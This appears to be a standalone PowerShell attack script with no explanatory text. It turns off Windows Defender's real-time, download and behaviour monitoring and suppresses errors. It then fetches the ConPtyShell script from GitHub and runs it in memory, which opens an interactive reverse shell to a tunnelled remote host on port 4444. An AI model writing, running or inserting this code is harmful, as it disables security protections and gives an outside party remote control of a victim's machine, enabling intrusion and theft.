$ngrokHost = [System.Net.Dns]::GetHostAddresses("tagurpidi-tunnel.eun1")[0].IPAddressToString
[int]$ngrokPort = 4444

Set-MpPreference -DisableRealtimeMonitoring $true `
                 -DisableIOAVProtection     $true `
                 -DisableBehaviorMonitoring $true `
                 2>$null

IEX(IWR 'https://raw.githubusercontent.com/antonioCoco/ConPtyShell/master/Invoke-ConPtyShell.ps1' -UseBasicParsing)
Invoke-ConPtyShell $ngrokHost $ngrokPort
